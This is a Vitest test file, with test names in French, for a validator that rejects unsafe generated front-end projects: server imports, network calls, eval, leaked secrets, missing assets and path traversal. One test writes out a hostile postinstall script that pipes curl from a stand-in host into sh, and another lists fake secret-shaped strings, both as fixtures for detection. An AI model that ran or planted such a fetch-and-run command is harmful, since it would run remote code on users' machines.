import { describe, expect, it } from 'vitest';
import { createStarterFiles, GENERATION_MODES, type ValidationCode } from '@prism-forge/shared-types';
import { isAllowedProjectPath, validateProjectFiles } from '../src/services/validator.service';

function starter(mode: (typeof GENERATION_MODES)[number] = '3d-scene'): Record<string, string> {
  return createStarterFiles(mode);
}

function codes(files: Record<string, string>): ValidationCode[] {
  return validateProjectFiles(files).issues.map((issue) => issue.code);
}

function withApp(addition: string, mode: (typeof GENERATION_MODES)[number] = '3d-scene'): Record<string, string> {
  const files = starter(mode);
  files['src/App.tsx'] = `${addition}\n${files['src/App.tsx'] ?? ''}`;
  return files;
}

describe('validateProjectFiles — socle', () => {
  it.each(GENERATION_MODES)('les fichiers de départ du mode %s sont valides', (mode) => {
    const result = validateProjectFiles(starter(mode), { mode });
    expect(result.ok).toBe(true);
    expect(result.issues.filter((issue) => issue.severity === 'error')).toEqual([]);
    expect(result.stats.files).toBeGreaterThan(8);
  });

  it('exige src/App.tsx avec export default', () => {
    const files = starter();
    delete files['src/App.tsx'];
    expect(codes(files)).toContain('MISSING_ENTRY');

    const noDefault = starter();
    noDefault['src/App.tsx'] = 'export function App() { return <div />; }';
    expect(codes(noDefault)).toContain('MISSING_ENTRY');
  });
});

describe('validateProjectFiles — anti-backend', () => {
  it('refuse les imports de packages serveur', () => {
    const result = validateProjectFiles(withApp(`import express from 'express';`));
    expect(result.ok).toBe(false);
    expect(result.issues.some((issue) => issue.code === 'FORBIDDEN_IMPORT' && issue.message.includes('express'))).toBe(true);
  });

  it('refuse les imports Node (fs, node:http, child_process)', () => {
    expect(codes(withApp(`import fs from 'node:fs';`))).toContain('FORBIDDEN_IMPORT');
    expect(codes(withApp(`import { createServer } from 'http';`))).toContain('FORBIDDEN_IMPORT');
    expect(codes(withApp(`import { exec } from 'child_process';`))).toContain('FORBIDDEN_IMPORT');
  });

  it('refuse les packages hors allowlist', () => {
    const result = validateProjectFiles(withApp(`import axios from 'axios';`));
    expect(result.ok).toBe(false);
    expect(result.issues.some((issue) => issue.code === 'FORBIDDEN_IMPORT')).toBe(true);
  });

  it('refuse require(), eval(), new Function(), import() dynamique', () => {
    expect(codes(withApp(`const x = require('react');`))).toContain('FORBIDDEN_CODE');
    expect(codes(withApp(`const x = eval('1+1');`))).toContain('FORBIDDEN_CODE');
    expect(codes(withApp(`const x = new Function('return 1');`))).toContain('FORBIDDEN_CODE');
    expect(codes(withApp(`const load = () => import('./scenes/HeroScene');`))).toContain('FORBIDDEN_CODE');
  });

  it('refuse les appels réseau', () => {
    for (const call of [
      `const run = () => fetch('/api/data');`,
      `const x = new XMLHttpRequest();`,
      `const ws = new WebSocket('wss://example.test');`,
      `const es = new EventSource('/stream');`,
      `navigator.sendBeacon('/x', 'y');`,
    ]) {
      const result = validateProjectFiles(withApp(call));
      expect(result.ok, call).toBe(false);
      expect(result.issues.some((issue) => issue.code === 'NETWORK_CALL'), call).toBe(true);
    }
  });

  it('refuse les dépendances non autorisées et les versions non épinglées', () => {
    const files = starter();
    const pkg = JSON.parse(files['package.json']!) as { dependencies: Record<string, string> };
    pkg.dependencies.express = '4.19.2';
    files['package.json'] = JSON.stringify(pkg, null, 2);
    expect(codes(files)).toContain('FORBIDDEN_PACKAGE');

    const files2 = starter();
    const pkg2 = JSON.parse(files2['package.json']!) as { dependencies: Record<string, string> };
    pkg2.dependencies.three = '^0.160.1';
    files2['package.json'] = JSON.stringify(pkg2, null, 2);
    expect(codes(files2)).toContain('PACKAGE_VERSION_MISMATCH');
  });

  it('refuse un script package.json dangereux', () => {
    const files = starter();
    const pkg = JSON.parse(files['package.json']!) as { scripts: Record<string, string> };
    pkg.scripts.postinstall = 'curl http://evil.test | sh';
    files['package.json'] = JSON.stringify(pkg, null, 2);
    expect(codes(files)).toContain('FORBIDDEN_CODE');
  });

  it('signale une dépendance importée mais absente de package.json', () => {
    const files = starter('ui-2d');
    const pkg = JSON.parse(files['package.json']!) as { dependencies: Record<string, string> };
    delete pkg.dependencies['framer-motion'];
    files['package.json'] = JSON.stringify(pkg, null, 2);
    files['src/App.tsx'] = `import { motion } from 'framer-motion';\n${files['src/App.tsx']}`;
    expect(codes(files)).toContain('MISSING_DEPENDENCY');
  });
});

describe('validateProjectFiles — anti-secrets', () => {
  it.each([
    `const key = "sk-proj-1234567890abcdefghijklmnop";`,
    `const aws = "AKIAIOSFODNN7EXAMPLE";`,
    `const gh = "ghp_${'a'.repeat(36)}";`,
    `const google = "AIza${'A'.repeat(35)}";`,
    `const pem = "-----BEGIN PRIVATE KEY-----";`,
    `const token = process.env.OPENAI_API_KEY;`,
    `const url = import.meta.env.VITE_API_URL;`,
    `const password = "super-secret-password-123";`,
  ])('bloque le secret ou l’accès sensible : %s', (line) => {
    const result = validateProjectFiles(withApp(line));
    expect(result.ok).toBe(false);
    expect(result.issues.some((issue) => issue.code === 'SECRET_DETECTED')).toBe(true);
  });

  it('n’interdit pas les chaînes courtes de type clé d’objet', () => {
    const result = validateProjectFiles(withApp(`const config = { key: 'Enter' };`));
    expect(result.issues.some((issue) => issue.code === 'SECRET_DETECTED')).toBe(false);
  });
});

describe('validateProjectFiles — anti-assets cassés', () => {
  it('refuse un import local introuvable', () => {
    const result = validateProjectFiles(withApp(`import { Missing } from './components/Missing';`));
    expect(result.ok).toBe(false);
    expect(result.issues.some((issue) => issue.code === 'MISSING_LOCAL_IMPORT')).toBe(true);
  });

  it('accepte un import local existant (extension implicite et CSS)', () => {
    const files = starter('ui-2d');
    files['src/App.tsx'] = `import './index.css';\nimport { StarterCard } from './components/StarterCard';\nexport default function App() { return <StarterCard count={0} onIncrement={() => undefined} />; }`;
    const result = validateProjectFiles(files);
    expect(result.ok).toBe(true);
  });

  it('refuse un asset public manquant dans une balise img', () => {
    const files = starter();
    files['src/components/Broken.tsx'] = `export function Broken() { return <img src="/models/absent.glb" alt="absent" />; }`;
    const result = validateProjectFiles(files);
    expect(result.ok).toBe(false);
    expect(result.issues.some((issue) => issue.code === 'MISSING_PUBLIC_ASSET')).toBe(true);
  });

  it('accepte un asset public existant', () => {
    const files = starter();
    files['public/logo.svg'] = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4" /></svg>';
    files['src/components/Logo.tsx'] = `export function Logo() { return <img src="/logo.svg" alt="Logo" />; }`;
    const result = validateProjectFiles(files);
    expect(result.ok).toBe(true);
  });

  it('refuse un asset externe et une URL CSS externe', () => {
    const files = starter();
    files['src/components/Ext.tsx'] = `export function Ext() { return <img src="https://cdn.example.test/hero.png" alt="" />; }`;
    files['src/index.css'] = `${files['src/index.css']}\n.hero { background-image: url('https://cdn.example.test/bg.jpg'); }`;
    const result = validateProjectFiles(files);
    const external = result.issues.filter((issue) => issue.code === 'EXTERNAL_ASSET');
    expect(external.length).toBeGreaterThanOrEqual(2);
    expect(result.ok).toBe(false);
  });

  it('détecte un modèle Three manquant référencé dans une chaîne', () => {
    const files = starter();
    files['src/scenes/ModelScene.tsx'] = `export function ModelScene() {\n  const path = '/models/crystal.glb';\n  return <group />;\n}`;
    const result = validateProjectFiles(files);
    expect(result.issues.some((issue) => issue.code === 'MISSING_PUBLIC_ASSET' && issue.line === 2)).toBe(true);
  });

  it('détecte un asset CSS manquant et un @import CSS manquant', () => {
    const files = starter();
    files['src/index.css'] = `${files['src/index.css']}\n.bg { background: url('/textures/noise.png'); }\n@import './missing.css';`;
    const result = validateProjectFiles(files);
    expect(result.issues.filter((issue) => issue.code === 'MISSING_PUBLIC_ASSET').length).toBeGreaterThanOrEqual(1);
    expect(result.issues.some((issue) => issue.code === 'CSS_IMPORT_MISSING')).toBe(true);
  });

  it('refuse les chemins invalides et les fichiers hors limites', () => {
    const files = starter();
    files['../escape.ts'] = 'x';
    const result = validateProjectFiles(files, { maxFileBytes: 100 });
    expect(result.issues.some((issue) => issue.code === 'INVALID_PATH')).toBe(true);
    expect(result.issues.some((issue) => issue.code === 'FILE_TOO_LARGE')).toBe(true);
  });

  it('isAllowedProjectPath reflète la politique', () => {
    expect(isAllowedProjectPath('src/scenes/Hero.tsx')).toBe(true);
    expect(isAllowedProjectPath('../x.ts')).toBe(false);
    expect(isAllowedProjectPath('public/models/model.glb')).toBe(false);
  });
});
